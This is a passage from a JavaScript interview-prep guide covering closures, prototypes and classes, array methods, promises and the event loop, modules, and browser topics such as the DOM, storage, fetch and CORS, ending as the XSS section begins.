A closure keeps its variables alive. If a long-lived closure holds something big, that memory is never freed.

```js
function setup() {
  const hugeData = new Array(1_000_000).fill('x');
  window.addEventListener('click', () => {
    console.log(hugeData.length); // keeps hugeData alive forever
  });
}
```

Fix: remove listeners you no longer need, and only capture what you use.

### ✅ Key takeaways

- **Scope:** inner can see outer, never the other way.
- **`let`/`const`** are block-scoped; **`var`** is function-scoped.
- **Hoisting:** `var` → `undefined`; `let`/`const` → TDZ error; function declarations → fully usable.
- **Closure** = a function plus the variables it remembers.
- Closures give you **private state** and **memory between calls**.

### 🗣️ How to answer "What is a closure?" in an interview

> "A closure is when a function remembers variables from the scope it was created in, even after that outer function has returned. For example, a counter function that keeps its own private `count`. They're used for data privacy, and in things like `once`, `memoize`, debounce and React hooks."

[⬆ Back to contents](#-contents)

---

## 8. Prototypes & Classes

> **In one line:** every object has a hidden link to another object (its *prototype*). If a property isn't found on the object, JS looks it up on the prototype.

🧪 **Practice:** `03-prototypes/`  ·  📌 **Why here:** `new` is built using `Constructor.call(obj, ...)` from Chapter 6.

### The big idea

```js
const arr = [1, 2, 3];
arr.push(4);
```

`arr` doesn't have its own `push`. So where does it come from?

👉 From `Array.prototype`: a shared object that all arrays link to.

```js
arr.hasOwnProperty('push');           // false: not arr's own
Object.getPrototypeOf(arr) === Array.prototype; // true
```

### The prototype chain ⛓️

When you read `obj.prop`, JS searches:

```
   arr
    │  not here? go up ↓
Array.prototype      (push, map, filter...)
    │  not here? go up ↓
Object.prototype     (toString, hasOwnProperty...)
    │  not here? go up ↓
  null               → stop, return undefined
```

That's why `arr.toString()` works: it's found two levels up.

```js
const animal = { eats: true };
const dog = Object.create(animal); // dog's prototype = animal
dog.barks = true;

dog.barks; // true (own property)
dog.eats;  // true (found on prototype)
dog.flies; // undefined (not found anywhere)
```

#### Reading looks up the chain. Writing does not.

```js
dog.eats = false;   // creates an OWN property on dog
animal.eats;        // still true
```

### Constructor functions

Before `class` existed, we made "blueprints" with plain functions:

```js
function Person(name) {
  this.name = name;           // own data, per object
}

Person.prototype.greet = function () {  // shared method
  return 'Hi, ' + this.name;
};

const a = new Person('Ana');
const b = new Person('Bo');

a.greet(); // 'Hi, Ana'
a.greet === b.greet; // true → ONE function shared by all
```

**Why put methods on the prototype?**
1000 people → still **1** `greet` function in memory. ✅

### What does `new` do? (interview favourite)

`new Person('Ana')` does 4 steps:

```js
// 1. Create an empty object
const obj = {};

// 2. Link it to the prototype
Object.setPrototypeOf(obj, Person.prototype);

// 3. Run the function with this = obj
Person.call(obj, 'Ana');

// 4. Return obj (unless the function returned its own object)
return obj;
```

You'll build this as `myNew` in the exercise.

### `prototype` vs `__proto__` 🤯

This confuses everyone. Here's the difference:

| | What it is | Who has it |
|---|---|---|
| `Fn.prototype` | The object that **future instances** will link to | Functions (and classes) |
| `obj.__proto__` | The object **this object** links to right now | Every object |

```js
const a = new Person('Ana');

a.__proto__ === Person.prototype; // true
```

> ✅ In real code use `Object.getPrototypeOf(obj)` instead of `__proto__`.

### `Object.create`

Make an object with a prototype you choose:

```js
const proto = { hello() { return 'hello!'; } };
const obj = Object.create(proto);
obj.hello(); // 'hello!'

const bare = Object.create(null); // no prototype at all, not even toString
```

### Classes = prototypes with nicer syntax

```js
class Animal {
  constructor(name) {
    this.name = name;
  }
  speak() {                       // goes on Animal.prototype
    return `${this.name} makes a sound`;
  }
}

class Dog extends Animal {
  speak() {
    return super.speak() + ' (woof!)';  // call the parent's version
  }
}

const d = new Dog('Rex');
d.speak(); // 'Rex makes a sound (woof!)'
```

Underneath, it's the same chain:

```
d → Dog.prototype → Animal.prototype → Object.prototype → null
```

```js
typeof Animal; // 'function': a class is still a function
```

#### Constructor with `extends`

If the child has a constructor, call `super()` **before** using `this`:

```js
class Dog extends Animal {
  constructor(name, breed) {
    super(name);        // runs Animal's constructor
    this.breed = breed; // ✅ now `this` exists
  }
}
```

### Checking things

```js
d instanceof Dog;     // true
d instanceof Animal;  // true: walks up the chain
```

`instanceof` asks: *"Is `Dog.prototype` anywhere in `d`'s chain?"*

| Check | Looks at |
|---|---|
| `obj.hasOwnProperty('x')` / `Object.hasOwn(obj, 'x')` | only the object itself |
| `'x' in obj` | the object **and** its whole chain |

### Watch out: shared state

```js
function Cart() {}
Cart.prototype.items = [];  // ❌ one array shared by ALL carts

const c1 = new Cart();
const c2 = new Cart();
c1.items.push('apple');
c2.items; // ['apple'] 😱
```

✅ **Data goes in the constructor (`this.items = []`). Methods go on the prototype.**

### ✅ Key takeaways

- Every object links to a **prototype**; lookups walk up the **chain** until `null`.
- Methods live on the prototype so they're **shared**, not copied.
- `new` = create object → link prototype → run constructor → return.
- `class` / `extends` / `super` are nicer syntax over the same prototypes.
- `prototype` (on functions) ≠ `__proto__` (on objects).

### 🗣️ How to answer "Explain prototypal inheritance"

> "Every JavaScript object has an internal link to another object called its prototype. When you access a property that doesn't exist on the object, JS looks it up the prototype chain until it finds it or reaches `null`. Classes are syntax on top of this: methods defined in a class live on its prototype and are shared by all instances."

[⬆ Back to contents](#-contents)

---

# Part 3: Working with Data

## 9. Array Methods

> **In one line:** instead of writing `for` loops, describe *what* you want: `map` to transform, `filter` to keep, `reduce` to combine.

🧪 **Practice:** `04-array-methods/`  ·  📌 **Why here:** Uses callbacks (Chapter 3). The polyfills live on `Array.prototype` (Chapter 8) and use `this` (Chapter 6).

### The callback pattern

Almost every array method takes a **callback**: a function it calls once per item.

The callback always receives:

```js
(element, index, array) => { ... }
```

```js
['a', 'b'].forEach((el, i) => console.log(i, el));
// 0 'a'
// 1 'b'
```

### The big three

#### `map`: transform every item

Same length in, same length out.

```js
const prices = [100, 200, 300];
const withTax = prices.map((p) => p * 1.1);
// [110, 220, 330]
```

```
[ 🍎, 🍎, 🍎 ]  →  map(cut)  →  [ 🍰, 🍰, 🍰 ]
```

#### `filter`: keep some items

The callback returns `true` (keep) or `false` (drop).

```js
const ages = [12, 25, 17, 40];
const adults = ages.filter((age) => age >= 18);
// [25, 40]
```

```
[ 🍎, 🍌, 🍎 ]  →  filter(isApple)  →  [ 🍎, 🍎 ]
```

#### `reduce`: combine everything into one value

```js
const total = [10, 20, 30].reduce((sum, n) => sum + n, 0);
// 60
```

```
[ 🍎, 🍌, 🍇 ]  →  reduce(blend)  →  🥤
```

### `reduce`, step by step

```js
[10, 20, 30].reduce((acc, n) => acc + n, 0);
```

| Step | `acc` (so far) | `n` (current) | returns |
|---|---|---|---|
| start | `0` (initial value) | | |
| 1 | 0 | 10 | 10 |
| 2 | 10 | 20 | 30 |
| 3 | 30 | 30 | **60** ✅ |

Whatever you **return** becomes the next `acc`.

#### Without an initial value

The first item becomes `acc`, and the loop starts from the second item:

```js
[10, 20, 30].reduce((acc, n) => acc + n); // 60
[].reduce((acc, n) => acc + n);           // ❌ TypeError
```

> ✅ Always pass an initial value. It's safer.

#### `reduce` can build anything

```js
// Count occurrences
['a', 'b', 'a'].reduce((counts, letter) => {
  counts[letter] = (counts[letter] || 0) + 1;
  return counts;
}, {});
// { a: 2, b: 1 }

// Group by
const people = [
  { name: 'Ana', city: 'Pune' },
  { name: 'Bo', city: 'Delhi' },
  { name: 'Cy', city: 'Pune' },
];
people.reduce((groups, p) => {
  (groups[p.city] ||= []).push(p.name);
  return groups;
}, {});
// { Pune: ['Ana', 'Cy'], Delhi: ['Bo'] }
```

### Chaining

Each method returns a new array, so you can chain:

```js
const orders = [
  { item: 'pen', price: 10, paid: true },
  { item: 'book', price: 200, paid: false },
  { item: 'bag', price: 500, paid: true },
];

const paidTotal = orders
  .filter((o) => o.paid)        // keep paid ones
  .map((o) => o.price)          // [10, 500]
  .reduce((sum, p) => sum + p, 0); // 510
```

### The other useful ones

| Method | Returns | Example |
|---|---|---|
| `find` | first matching **item** (or `undefined`) | `users.find(u => u.id === 2)` |
| `findIndex` | its **index** (or `-1`) | `users.findIndex(u => u.id === 2)` |
| `some` | `true` if **any** match | `nums.some(n => n < 0)` |
| `every` | `true` if **all** match | `nums.every(n => n > 0)` |
| `includes` | `true` if the value is in there | `[1, 2].includes(2)` |
| `forEach` | `undefined`, just runs code | `list.forEach(x => console.log(x))` |
| `flat` | nested arrays flattened | `[1, [2, [3]]].flat(Infinity)` |
| `flatMap` | `map` then `flat(1)` | `['a b', 'c'].flatMap(s => s.split(' '))` |

#### `map` vs `forEach`

```js
const doubled = [1, 2].map((x) => x * 2);       // [2, 4]
const nothing = [1, 2].forEach((x) => x * 2);   // undefined
```

- Need a **new array**? → `map`
- Just doing something (logging, saving)? → `forEach`

> ⚠️ You can't `break` out of `forEach`. Use `for...of`, `some`, or `find` if you need to stop early.

### Mutating vs non-mutating ⚠️

Some methods **change the original array**. This matters a lot in React (state must not be mutated).

| 🔴 Changes the original | 🟢 Returns a new array |
|---|---|
| `push`, `pop` | `map`, `filter` |
| `shift`, `unshift` | `slice`, `concat` |
| `splice` | `flat`, `flatMap` |
| `sort`, `reverse` | `toSorted`, `toReversed` |
| `fill` | `toSpliced`, `with` |

```js
const nums = [3, 1, 2];
const sorted = nums.toSorted(); // [1, 2, 3], nums unchanged ✅
nums.sort();                    // nums is now [1, 2, 3]
```

#### `slice` vs `splice`

```js
const arr = ['a', 'b', 'c', 'd'];

arr.slice(1, 3);   // ['b', 'c'] → copy, arr unchanged
arr.splice(1, 2);  // ['b', 'c'] → REMOVED from arr, arr is now ['a', 'd']
```

### `sort` gotcha

By default, `sort` compares as **strings**:

```js
[10, 1, 5, 100].sort();                // [1, 10, 100, 5] 😱
[10, 1, 5, 100].sort((a, b) => a - b); // [1, 5, 10, 100] ✅
```

Compare function rule: return a **negative** number → `a` comes first, **positive** → `b` comes first.

```js
users.sort((a, b) => a.age - b.age);              // by age, ascending
users.sort((a, b) => a.name.localeCompare(b.name)); // by name
```

### Handy tricks

```js
[...new Set([1, 2, 2, 3])];        // remove duplicates → [1, 2, 3]
Array.from({ length: 3 }, (_, i) => i); // [0, 1, 2]
const [first, ...rest] = [1, 2, 3]; // first = 1, rest = [2, 3]
arr.at(-1);                        // last item
```

### ✅ Key takeaways

- `map` → transform, `filter` → keep some, `reduce` → combine into one.
- In `reduce`, what you return becomes the next accumulator. Always give an initial value.
- Know which methods **mutate** (`push`, `splice`, `sort`...) and which don't.
- Default `sort` is alphabetical. Pass `(a, b) => a - b` for numbers.

[⬆ Back to contents](#-contents)

---

# Part 4: Async & Modern JavaScript

## 10. Promises, async/await & the Event Loop

> **In one line:** JS runs one thing at a time. Slow work (network, timers) is handed off, and its result comes back later through a **queue**.

🧪 **Practice:** `06-promises-event-loop/`  ·  📌 **Why here:** Uses callbacks and closures. Needed for fetch, timers, React effects and Node.

### Why async?

JS has **one thread**: it can only do one thing at a time.

If fetching data took 3 seconds and JS just *waited*, the whole page would freeze ❄️ for 3 seconds. No clicks, no scrolling.

So instead, JS says:

> "Hey browser, fetch this for me. **Call me back** when it's done. Meanwhile I'll keep going."

```js
console.log('1. start');
setTimeout(() => console.log('3. timer done'), 1000);
console.log('2. keep going');

// 1. start
// 2. keep going
// 3. timer done  (1s later)
```

### Callbacks → callback hell

The original way: pass a function to call when done.

```js
getUser(1, (user) => {
  getPosts(user.id, (posts) => {
    getComments(posts[0].id, (comments) => {
      console.log(comments);   // 😵 pyramid of doom
    });
  });
});
```

Problems: hard to read, and error handling has to be repeated at every level. **Promises fix this.**

### Promises

A **Promise** is an object that represents a value that will arrive **later**.

Think of a restaurant buzzer 📟: you don't have your food yet, but you have something that will tell you when it's ready (or that something went wrong).

#### 3 states

```
            ┌──▶ ✅ fulfilled  (got a value)
 ⏳ pending ─┤
            └──▶ ❌ rejected   (got an error)
```

Once fulfilled or rejected, it's **settled** and never changes again.

#### Creating one

```js
const promise = new Promise((resolve, reject) => {
  setTimeout(() => {
    const ok = true;
    if (ok) resolve('🍕 here is your pizza');
    else reject(new Error('🔥 kitchen on fire'));
  }, 1000);
});
```

> ⚠️ The function you pass to `new Promise` runs **immediately** (synchronously). Only `.then` callbacks are delayed.

#### Using one

```js
promise
  .then((food) => console.log(food))     // on success
  .catch((err) => console.log(err.message)) // on error
  .finally(() => console.log('done'));   // always
```

### Chaining ⛓️

`.then` **returns a new promise**, so you can chain. The callback hell from above becomes flat:

```js
getUser(1)
  .then((user) => getPosts(user.id))      // return a promise → next .then waits for it
  .then((posts) => getComments(posts[0].id))
  .then((comments) => console.log(comments))
  .catch((err) => console.error(err));    // ONE catch for every step
```

#### Chaining rules

| Inside `.then` you... | The next `.then` gets... |
|---|---|
| `return 5` | `5` |
| `return somePromise` | its result (after waiting) |
| return nothing | `undefined` |
| `throw err` | skipped; jumps to the next `.catch` |

> ⚠️ #1 bug: **forgetting `return`** inside `.then`. Then the chain doesn't wait.

#### After `.catch`, the chain continues

```js
Promise.reject(new Error('fail'))
  .catch(() => 'recovered')
  .then((x) => console.log(x)); // 'recovered'
```

### async / await ✨

Same promises, but the code **looks synchronous**.

```js
async function showComments() {
  try {
    const user = await getUser(1);
    const posts = await getPosts(user.id);
    const comments = await getComments(posts[0].id);
    console.log(comments);
  } catch (err) {
    console.error(err);
  }
}
```

#### Rules

- `async` function → **always returns a promise**.
- `await` pauses **that function only** until the promise settles. The rest of the app keeps running.
- `await` can only be used inside an `async` function (or at the top level of an ES module).
- Errors → use `try / catch`.

```js
async function getNumber() {
  return 42;
}
getNumber();               // Promise { 42 }, not 42!
getNumber().then(console.log); // 42
```

### Sequential vs parallel ⚡

```js
// 🐢 Sequential: 1s + 1s + 1s = 3s
const a = await fetchA();
const b = await fetchB();
const c = await fetchC();

// 🚀 Parallel: all start together, ~1s total
const [a, b, c] = await Promise.all([fetchA(), fetchB(), fetchC()]);
```

Use sequential only when a step **needs** the previous result.

> ⚠️ `array.forEach(async ...)` does **not** wait. Use `for...of` with `await`, or `Promise.all(array.map(...))`.

### Promise combinators

| Method | Resolves when | Rejects when | Use it for |
|---|---|---|---|
| `Promise.all` | **all** succeed → array of results | **any one** fails | load everything a page needs |
| `Promise.allSettled` | **all** finish (never rejects) | never | show which uploads succeeded/failed |
| `Promise.race` | the **first** to finish succeeds | the **first** to finish fails | timeouts |
| `Promise.any` | the **first success** | **all** fail (`AggregateError`) | fastest of several mirrors |

```js
// Timeout with race
const timeout = (ms) => new Promise((_, reject) =>
  setTimeout(() => reject(new Error('Too slow')), ms));

await Promise.race([fetch('/api'), timeout(5000)]);
```

### The event loop 🔄

This is **how** "later" actually works.

#### The pieces

```
┌──────────────┐     ┌──────────────────────────┐
│  Call Stack  │     │  Browser / Node APIs     │
│  (runs code) │────▶│  timers, fetch, events   │
└──────────────┘     └────────────┬─────────────┘
       ▲                          │ when done, callback goes to a queue
       │                          ▼
       │     ┌─────────────────────────────────────────┐
       │     │ 🟢 Microtask queue (VIP)                │
       │     │    .then, await, queueMicrotask         │
       │     ├─────────────────────────────────────────┤
       └─────│ 🔵 Macrotask queue (normal)             │
   Event     │    setTimeout, setInterval, clicks, I/O │
   Loop      └─────────────────────────────────────────┘
```

#### The loop's rules

1. Run all the **synchronous** code until the call stack is empty.
2. Run **ALL** microtasks (and any new ones they add).
3. Run **ONE** macrotask.
4. Go back to step 2.

> 💡 Microtasks are VIPs 🎟️: they **always** go before the next `setTimeout`, even a `setTimeout(..., 0)`.

#### Worked example

```js
console.log('A');

setTimeout(() => console.log('B'), 0);

Promise.resolve().then(() => console.log('C'));

console.log('D');
```

| Step | What happens | Output |
|---|---|---|
| 1 | `console.log('A')`: sync | **A** |
| 2 | `setTimeout` → callback goes to 🔵 macrotask queue | |
| 3 | `.then` → callback goes to 🟢 microtask queue | |
| 4 | `console.log('D')`: sync | **D** |
| 5 | Stack empty → run all 🟢 microtasks | **C** |
| 6 | Run one 🔵 macrotask | **B** |

**Output: `A D C B`**

#### Where does `await` fit?

The code **after** `await` becomes a microtask.

```js
async function run() {
  console.log('1');
  await null;
  console.log('3');  // ← microtask
}
run();
console.log('2');

// 1 2 3
```

#### Node extra: `process.nextTick`

In Node, `process.nextTick` callbacks run even **before** promise microtasks.

### ✅ Key takeaways

- JS is single-threaded; slow work is handed off, and results come back via queues.
- A promise is **pending → fulfilled or rejected**, once.
- **Return** promises inside `.then`; one `.catch` handles the whole chain.
- `async` functions always return a promise; `await` pauses only that function.
- Independent work? → `Promise.all` for parallel speed.
- Event loop order: **sync → all microtasks → one macrotask → repeat**.

### 🗣️ How to answer "Explain the event loop"

> "JavaScript runs on a single call stack. Async work like timers and network requests is handled by the browser or Node, and when it's done, its callback is queued. The event loop waits until the call stack is empty, then runs every microtask (promise callbacks, code after `await`) and then one macrotask (like a `setTimeout` callback), and repeats. That's why a resolved promise's `.then` runs before a `setTimeout` of 0."

[⬆ Back to contents](#-contents)

---

## 11. Modern JS: Classes, Errors, Generators & Modules

> **In one line:** the ES6+ features that interviewers expect you to know, and that React and Node code uses every day.

🧪 **Practice:** `11-modern-js/`  ·  📌 **Why here:** Async error handling needs promises (Chapter 10). Modules are needed for React and Node.

### Quick wins: everyday syntax

```js
// Template literals
const msg = `Hi ${name}, you have ${count} messages`;

// Default parameters (used only when the arg is undefined)
function greet(name = 'guest') { return `Hi ${name}`; }

// Shorthand properties & methods
const age = 25;
const user = { age, greet() { return 'hi'; } }; // same as { age: age, greet: function () {...} }

// Computed keys
const field = 'email';
const form = { [field]: 'a@b.com' };           // { email: 'a@b.com' }

// Logical assignment
user.name ||= 'Anonymous'; // set if falsy
user.score ??= 0;          // set if null/undefined
user.token &&= 'refreshed'; // set only if truthy
```

### Classes in depth 🏛️

```js
class BankAccount {
  // public field
  owner;
  // private field: only usable inside the class
  #balance = 0;
  // static: belongs to the class, not instances
  static bankName = 'JS Bank';
  static #count = 0;

  constructor(owner) {
    this.owner = owner;
    BankAccount.#count++;
  }

  deposit(amount) {
    if (amount <= 0) throw new Error('Invalid amount');
    this.#balance += amount;
    return this; // allows chaining: acc.deposit(5).deposit(10)
  }

  // getter: read like a property
  get balance() {
    return this.#balance;
  }

  // setter: assign like a property
  set nickname(value) {
    this._nickname = value.trim();
  }

  static count() {
    return BankAccount.#count;
  }
}

const acc = new BankAccount('Ana');
acc.deposit(100);
acc.balance;           // 100 (getter, no ())
acc.#balance;          // ❌ SyntaxError: private
BankAccount.bankName;  // 'JS Bank'
acc.bankName;          // undefined: static isn't on instances
```

| Feature | Syntax | Lives on |
|---|---|---|
| Public field | `owner;` | each instance |
| Private field | `#balance` | each instance, hidden |
| Method | `deposit() {}` | the prototype (shared) |
| Static | `static x` | the class itself |
| Getter / setter | `get x()` / `set x(v)` | the prototype |

> 💡 `#private` is **truly** private (enforced by the language). The old `_name` convention is just a polite "please don't touch".

### Error handling 🧯

#### try / catch / finally

```js
try {
  const data = JSON.parse(badString);
} catch (err) {
  console.error('Could not parse:', err.message);
} finally {
  console.log('always runs'); // cleanup: close files, hide spinners
}
```

#### Always throw `Error` objects

```js
throw 'oops';             // ❌ no stack trace
throw new Error('oops');  // ✅ has .message and .stack
```

#### Built-in error types

| Type | When |
|---|---|
| `ReferenceError` | using an undeclared variable |
| `TypeError` | wrong type: `undefined.x`, calling a non-function |
| `SyntaxError` | invalid code / bad JSON |
| `RangeError` | a number out of range, stack overflow |

#### Custom errors

```js
class ValidationError extends Error {
  constructor(field, message) {
    super(message);
    this.name = 'ValidationError';
    this.field = field;
  }
}

try {
  throw new ValidationError('email', 'Email is required');
} catch (err) {
  if (err instanceof ValidationError) {
    console.log(`${err.field}: ${err.message}`);
  } else {
    throw err; // not ours, so re-throw
  }
}
```

#### ⚠️ try/catch can't catch "later" errors

```js
try {
  setTimeout(() => { throw new Error('boom'); }, 0);
} catch (e) {
  console.log('caught'); // ❌ never runs: the error happens AFTER try finished
}
```

For async code, use `try/catch` **with `await`**, or `.catch()` on the promise.

#### `finally` can override `return`

```js
function f() {
  try { return 'try'; }
  finally { return 'finally'; }
}
f(); // 'finally' 😅
```

### Iterators & iterables 🔁

An **iterable** is anything `for...of` and `...spread` can loop over: arrays, strings, Maps, Sets...

It works because they have a `[Symbol.iterator]` method that returns an **iterator**: an object with `next()`.

```js
const it = [10, 20][Symbol.iterator]();
it.next(); // { value: 10, done: false }
it.next(); // { value: 20, done: false }
it.next(); // { value: undefined, done: true }
```

#### Make your own object iterable

```js
const range = {
  from: 1,
  to: 3,
  [Symbol.iterator]() {
    let current = this.from;
    const last = this.to;
    return {
      next: () =>
        current <= last
          ? { value: current++, done: false }
          : { value: undefined, done: true },
    };
  },
};

[...range];                 // [1, 2, 3]
for (const n of range) {}   // works!
```

> 💡 Plain objects are **not** iterable: `for (const x of {})` → TypeError. Use `Object.entries(obj)`.

### Generators ⚙️

A generator is a function that can **pause** (`yield`) and **resume** later.

```js
function* countUp() {
  yield 1;
  yield 2;
  yield 3;
}

const gen = countUp();   // nothing runs yet!
gen.next(); // { value: 1, done: false }
gen.next(); // { value: 2, done: false }
gen.next(); // { value: 3, done: false }
gen.next(); // { value: undefined, done: true }

[...countUp()]; // [1, 2, 3]: generators are iterable
```

#### Why use them?

**Lazy / infinite sequences.** Values are produced only when asked for:

```js
function* idGenerator() {
  let id = 1;
  while (true) yield id++;   // infinite, but safe: it pauses each time
}
const ids = idGenerator();
ids.next().value; // 1
ids.next().value; // 2
```

The same `range` from above, much shorter:

```js
const range = {
  *[Symbol.iterator]() {
    for (let i = 1; i <= 3; i++) yield i;
  },
};
```

**Two-way communication:** `next(value)` sends a value **into** the paused `yield`:

```js
function* chat() {
  const name = yield 'What is your name?';
  yield `Hello, ${name}!`;
}
const c = chat();
c.next().value;       // 'What is your name?'
c.next('Ana').value;  // 'Hello, Ana!'
```

> 💡 Redux-Saga is built on generators. `async/await` is conceptually "generators + promises".

### Symbols 🔑

A `Symbol` is a **unique**, hidden-ish key.

```js
const id = Symbol('id');
const user = { name: 'Ana', [id]: 123 };

Symbol('id') === Symbol('id'); // false: always unique
Object.keys(user);             // ['name']: symbols are skipped
JSON.stringify(user);          // '{"name":"Ana"}'
```

Uses: keys that can't clash with anything (like in `myCall`), and **well-known symbols** that hook into the language: `Symbol.iterator`, `Symbol.toPrimitive`.

### Modules: ESM vs CommonJS 📦

#### ES Modules (ESM): the standard

```js
// math.js
export const PI = 3.14;              // named export
export function add(a, b) { return a + b; }
export default function multiply(a, b) { return a * b; } // default export

// app.js
import multiply, { add, PI } from './math.js';
import * as math from './math.js';  // everything as one object
const { heavy } = await import('./heavy.js'); // dynamic: loads on demand
```

#### CommonJS (CJS): classic Node

```js
// math.js
const add = (a, b) => a + b;
module.exports = { add };

// app.js
const { add } = require('./math');
```

#### Differences (frequently asked)

| | CommonJS | ES Modules |
|---|---|---|
| Syntax | `require` / `module.exports` | `import` / `export` |
| Loading | **synchronous** | **asynchronous** |
| When resolved | at runtime (can `require` inside an `if`) | statically, before running (enables tree-shaking) |
| Imported values | a **copy** of the export | a **live binding** (sees updates) |
| Top-level `await` | ❌ | ✅ |
| `this` at top level | `module.exports` | `undefined` |
| `__dirname` | ✅ | ❌ use `import.meta.dirname` |
| Used in | older Node code | browsers, React, modern Node |

> 💡 **Tree-shaking** = bundlers removing exports you never import. It only works with ESM because imports are known before the code runs.

#### Named vs default export

- **Named:** many per file, import with the **exact name** in `{ }`.
- **Default:** one per file, import with **any name**, no braces.

### Proxy & Reflect 🪞

A `Proxy` wraps an object and **intercepts** operations on it (get, set, delete...).

```js
const user = { name: 'Ana', age: 25 };

const validated = new Proxy(user, {
  set(target, key, value) {
    if (key === 'age' && typeof value !== 'number') {
      throw new TypeError('age must be a number');
    }
    return Reflect.set(target, key, value); // do the normal thing
  },
  get(target, key) {
    return key in target ? Reflect.get(target, key) : `No "${key}" here`;
  },
});

validated.age = 30;       // ✅
validated.age = 'thirty'; // ❌ TypeError
validated.email;          // 'No "email" here'
```

`Reflect` has one method per operation, doing the **default** behaviour. Use it inside proxy traps.

> 💡 Vue 3's reactivity and libraries like MobX and Immer are built on `Proxy`.

### ✅ Key takeaways

- Classes: `#private`, `static`, `get`/`set`. Methods live on the prototype.
- Throw `Error` objects; extend `Error` for custom types; try/catch only catches **synchronous** errors (or awaited ones).
- **Iterable** = has `[Symbol.iterator]`. Generators (`function*` + `yield`) make iterables easily and lazily.
- **ESM vs CJS:** static vs runtime, live bindings vs copies, tree-shaking.
- `Proxy` intercepts object operations; `Reflect` performs the default ones.

[⬆ Back to contents](#-contents)

---

# Part 5: The Browser

## 12. DOM, Rendering, Storage, Network & Security

> **In one line:** how JS talks to the page, how the page gets drawn, where data is stored, and how to keep it all fast and safe.

🧪 **Practice:** `12-browser/`  ·  📌 **Why here:** `fetch` uses promises (Chapter 10). The DOM basics are needed before DOM events (Chapter 15).

### The DOM 🌳

The **DOM** (Document Object Model) is the page as a **tree of objects** that JS can read and change.

```html
<body>
  <h1>Hello</h1>
  <ul id="list"><li>One</li></ul>
</body>
```

```
document
 └── html
      └── body
           ├── h1  "Hello"
           └── ul#list
                └── li  "One"
```

#### Common operations

```js
// Find
const list = document.querySelector('#list');     // first match
const items = document.querySelectorAll('li');    // all matches (NodeList)

// Create & add
const li = document.createElement('li');
li.textContent = 'Two';
list.append(li);

// Change
li.classList.add('active');
li.setAttribute('data-id', '2');
li.style.color = 'red';

// Remove
li.remove();
```

#### `textContent` vs `innerHTML` ⚠️

```js
el.textContent = userInput; // ✅ safe: shown as plain text
el.innerHTML = userInput;   // ❌ dangerous: parsed as HTML → XSS attacks
```

### How a page is rendered 🎨

The **critical rendering path**:

```
HTML ──▶ DOM ──┐
               ├──▶ Render Tree ──▶ Layout ──▶ Paint ──▶ Composite
CSS ──▶ CSSOM ─┘                  (where?)   (pixels)  (layers)
```

1. **DOM:** built from the HTML.
2. **CSSOM:** built from the CSS.
3. **Render tree:** DOM + CSSOM, only the visible nodes.
4. **Layout (reflow):** calculate the size and position of everything.
5. **Paint:** fill in the pixels (colours, text, images).
6. **Composite:** stack the layers onto the screen.

#### Reflow vs repaint

| | Reflow (layout) 🐢 | Repaint 🐇 |
|---|---|---|
| What | recalculate positions & sizes | redraw pixels only |
| Triggered by | width, height, margin, font-size, adding/removing elements | color, background, visibility |
| Cost | **expensive** (can affect the whole page) | cheaper |

`transform` and `opacity` can skip both: they're handled by the compositor (often on the GPU). Use them for animations. ✅

#### Layout thrashing 💥

Reading layout (`offsetHeight`) right after writing styles forces the browser to reflow **again and again**:

```js
// ❌ read, write, read, write... = a reflow every loop
for (const box of boxes) {
  box.style.width = box.offsetWidth + 10 + 'px';
}

// ✅ read everything first, then write everything
const widths = boxes.map((b) => b.offsetWidth);
boxes.forEach((b, i) => (b.style.width = widths[i] + 10 + 'px'));
```

### Loading scripts: `async` vs `defer` 📜

A normal `<script>` **stops HTML parsing** while it downloads and runs.

```
normal:  HTML ████▌ ⏸ download+run ▶ ████████
async:   HTML ██████████▌ ⏸ run ▶ ████        (runs as soon as downloaded)
defer:   HTML ████████████████ ▶ run           (runs after the HTML is parsed)
              └─ download in parallel ─┘
```

| | Blocks parsing? | When it runs | Order kept? | Use for |
|---|---|---|---|---|
| `<script>` | ✅ yes | immediately | ✅ | rarely |
| `async` | only while running | as soon as it downloads | ❌ | independent scripts (analytics) |
| `defer` | ❌ | after the HTML is parsed | ✅ | your app scripts ✅ |

#### `DOMContentLoaded` vs `load`

- `DOMContentLoaded`: the HTML is parsed and the DOM is ready (images may still be loading).
- `load`: **everything** is loaded, including images and stylesheets.

### Storage: localStorage, sessionStorage, cookies 🍪

| | `localStorage` | `sessionStorage` | Cookies |
|---|---|---|---|
| Size | ~5–10 MB | ~5 MB | ~4 KB |
| Expires | never (until cleared) | when the tab closes | a date you set |
| Shared across tabs | ✅ | ❌ (per tab) | ✅ |
| Sent to the server | ❌ | ❌ | ✅ **automatically**, with every request |
| Readable by JS | ✅ | ✅ | ✅ unless `HttpOnly` |

```js
localStorage.setItem('theme', 'dark');
localStorage.getItem('theme'); // 'dark'

// ⚠️ Only stores strings!
localStorage.setItem('user', JSON.stringify({ name: 'Ana' }));
JSON.parse(localStorage.getItem('user'));
```

#### Cookie security flags

| Flag | Meaning |
|---|---|
| `HttpOnly` | JS **can't** read it → protects against XSS stealing it |
| `Secure` | only sent over HTTPS |
| `SameSite=Strict/Lax` | not sent on cross-site requests → protects against CSRF |

> 🔐 Auth tokens: an `HttpOnly; Secure; SameSite` cookie is safer than `localStorage` (which any injected script can read).

### `fetch` & its traps 🌐

```js
async function getUser(id) {
  const res = await fetch(`/api/users/${id}`);
  if (!res.ok) {                        // ⚠️ YOU must check this
    throw new Error(`HTTP ${res.status}`);
  }
  return res.json();                    // also returns a promise
}

// POST
await fetch('/api/users', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ name: 'Ana' }),
});
```

> ⚠️ **`fetch` does NOT reject on 404 or 500.** It only rejects on network failure. Always check `res.ok`.

#### Cancelling a request: `AbortController`

```js
const controller = new AbortController();
fetch('/api/search?q=js', { signal: controller.signal })
  .catch((err) => {
    if (err.name === 'AbortError') console.log('cancelled');
  });

controller.abort(); // cancel it (e.g. the user typed again, or the component unmounted)
```

### CORS 🚧

**Same-origin policy:** by default, JS on `site-a.com` **can't read responses** from `api.site-b.com`.

Origin = **protocol + domain + port**. `http://localhost:3000` and `http://localhost:5000` are **different** origins.

**CORS** (Cross-Origin Resource Sharing) is how the **server** says "I allow this origin":

```
Access-Control-Allow-Origin: https://site-a.com
```

#### Preflight requests

For "non-simple" requests (e.g. `PUT`/`DELETE`, JSON content type, custom headers), the browser first sends an **`OPTIONS`** request to ask permission. Only if the server says yes does the real request go out.

> 🗣️ "Why does my request work in Postman but not the browser?" → CORS is enforced **by browsers only**. The fix is on the **server** (e.g. the `cors` middleware in Express), not in frontend code.

### Security: XSS & CSRF 🛡️

#### XSS (Cross-Site Scripting)

